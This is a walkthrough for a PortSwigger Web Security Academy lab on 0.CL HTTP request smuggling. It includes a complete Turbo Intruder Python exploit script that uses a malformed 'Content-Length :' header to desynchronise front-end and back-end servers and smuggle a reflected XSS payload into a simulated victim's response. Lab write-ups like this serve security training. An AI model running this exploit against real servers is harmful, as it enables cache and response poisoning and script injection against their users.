# 0.CL Request Smuggling

**Lab:** [0.CL request smuggling](https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-0cl-request-smuggling) (PortSwigger Web Security Academy)

**Tooling:** Burp Suite, [Turbo Intruder](https://github.com/portswigger/turbo-intruder) (BApp Store extension)

---

## Objective

Exploit a 0.CL request smuggling flaw so that Carlos executes `alert(1)` in his browser.

## The primitive

A **0.CL desync**: the front-end concludes a request has no body while the back-end concludes it has a body of length N.

Reaching the goal requires a **double desync**: the 0.CL condition is first established, then converted into a CL.0 condition that poisons the next request on the connection.

> **Read alongside:** [What is a gadget here?](./gadgets-for-desync.md) explains early-response gadgets and why the 0.CL deadlock is otherwise unexploitable. That piece covers *why* this chain works; this one covers *how* to run it.

---

## How the desync is induced

This is the single most important detail in the exploit, and it is easy to mistake for a typo.

Stage 1 sends this header:

```http
Content-Length : 34
```

**The space before the colon is deliberate and load-bearing.**

- The **front-end** does not recognize `Content-Length ` (with trailing space) as a valid `Content-Length` header. It treats the request as having **no body**, the `0` in 0.CL.
- The **back-end** normalizes the header name, accepts it, and waits for **N bytes** of body, the `CL` in 0.CL.

That disagreement *is* the desync. Removing the space, or letting an editor "clean up" the header, collapses both parsers to the same interpretation and the exploit stops working with no obvious error.

---

## Step 1: Capture baseline traffic and identify a gadget

1. Open the lab through Burp Proxy.
2. In **Proxy → HTTP history**, locate the homepage request:

   ```http
   GET / HTTP/1.1
   Host: <LAB-HOST>.web-security-academy.net
   ```

3. Note the active lab subdomain, referred to below as `<LAB-HOST>`.
4. Identify a static resource returning **200**. From observed traffic:

   | Path | Status |
   |---|---|
   | `/resources/labheader/js/labHeader.js` | **200** |
   | `/resources/labheader/css/academyLabHeader.css.map` | 404 |
   | `/resources/css/labsBlog.css.map` | 400 |

   `/resources/labheader/js/labHeader.js` is the gadget used below.

> **Observed across multiple solves:** this is not a strict requirement. Other paths under `/resources/...` work reliably, including ones absent from the initial traffic capture (e.g. `/resources/css/anything`). The static file handler is what matters, not the specific file.

## Step 2: Build a clean seed request

Turbo Intruder takes only the scheme, host, and port from the request it is launched against, but starting from a clean request keeps the workflow readable.

1. Right-click the `GET /` request → **Send to Repeater**.
2. Reduce it to:

   ```http
   GET / HTTP/1.1
   Host: <LAB-HOST>.web-security-academy.net
   User-Agent: foo
   Accept: text/html
   Connection: close
   ```

3. Send once and confirm a normal homepage response.

## Step 3: Sanity-check the gadget

Optional, but it isolates a gadget problem from a script problem later.

```http
GET /resources/labheader/js/labHeader.js HTTP/1.1
Host: <LAB-HOST>.web-security-academy.net
```

Confirm a `200` with the JavaScript body. The path is now a validated early-response gadget.

## Step 4: Launch Turbo Intruder

From the seed request tab: right-click → **Extensions → Turbo Intruder**.

## Step 5: Exploit script

Two values need editing: `host` and, optionally, `GADGET_PATH`.

```python
# 0.CL double-desync exploit

host = '<LAB-HOST>.web-security-academy.net'          # <<< EDIT per lab session
GADGET_PATH = '/resources/labheader/js/labHeader.js'  # <<< any 200-returning static path

def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=10,
        requestsPerConnection=1,
        engine=Engine.BURP,
        maxRetriesPerRequest=0,
        timeout=15
    )

    # Stage 1: early-response gadget.
    # NOTE: the space in 'Content-Length :' is intentional. It is what splits
    # front-end (no body) from back-end (N-byte body). See "How the desync is
    # induced" above. %s is substituted with len(stage2_chopped).
    stage1 = '''POST ''' + GADGET_PATH + ''' HTTP/1.1
Host: '''+host+'''
Content-Type: application/x-www-form-urlencoded
Connection: keep-alive
Content-Length : %s

'''

    # The payload that ultimately reaches the victim, carried in User-Agent
    # so it is reflected into the blog post page.
    smuggled = '''GET /post?postId=8 HTTP/1.1
User-Agent: a"/><script>alert(1)</script>
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1'''

    # Stage 2, part 1: consumed by the back-end as the body promised in stage 1.
    stage2_chopped = '''OPTIONS / HTTP/1.1
Content-Length: 123
X: Y'''

    # Stage 2, part 2: first bytes the back-end reads as a *new* request.
    stage2_revealed = '''GET /404 HTTP/1.1
Host: '''+host+'''
User-Agent: foo
Content-Type: application/x-www-form-urlencoded
Connection: keep-alive

'''

    # Victim traffic: stands in for Carlos's periodic GET /
    victim = '''GET / HTTP/1.1
Host: '''+host+'''
User-Agent: foo

'''

    if '%s' not in stage1:
        raise Exception('Place %s in the Content-Length header value')

    if not stage1.endswith('\r\n\r\n'):
        raise Exception('Stage1 must end with a blank line and carry no body')

    while True:
        engine.queue(stage1, len(stage2_chopped), label='stage1', fixContentLength=False)
        engine.queue(stage2_chopped + stage2_revealed + smuggled, label='stage2')
        engine.queue(victim, label='victim')


def handleResponse(req, interesting):
    table.add(req)

    if req.label == 'victim' and 'Congratulations' in req.response:
        req.engine.cancel()
```

Two script details worth noting:

- **`fixContentLength=False`** on the stage 1 queue. Turbo Intruder normally recalculates `Content-Length` to match the body. That would undo the entire attack, so the correction is disabled and the length is supplied manually via `%s`.
- **`postId=8`** may differ between lab instances. If the payload never lands, confirm the blog post ID exists.

## Step 6: Run and confirm

1. Click **Attack**.
2. Expect noise. A mix of 200, 400, and 404 responses across the `stage1`, `stage2`, and `victim` labels is normal; the race does not succeed on every connection.
3. On success, the lab's simulated victim client receives a response assembled from the smuggled request, the reflected `User-Agent` fires, and the lab page reports **"Congratulations, you solved the lab!"**
4. `handleResponse` detects this on a `victim` response and calls `req.engine.cancel()` to stop the attack.

---

## Why the chain reaches the victim

Condensed, with the full reasoning in [the gadget writeup](./gadgets-for-desync.md):

1. **Stage 1** hits a static handler that responds *before* reading the promised body. The front-end sees a completed transaction and keeps the connection pooled; the back-end has left N bytes unread.
2. **Stage 2** supplies those bytes. `stage2_chopped` satisfies the outstanding body, and everything after it, `stage2_revealed` plus `smuggled`, sits on the connection as the beginning of a fresh request. The 0.CL condition has now become a CL.0 condition.
3. **The victim's request** is appended to that poisoned prefix and answered with a page built from the attacker-controlled `User-Agent`.

---

## References

- [HTTP/1.1 must die: the desync endgame](https://portswigger.net/research/http1-must-die) (James Kettle, PortSwigger Research)
- [Request smuggling: Web Security Academy](https://portswigger.net/web-security/request-smuggling)
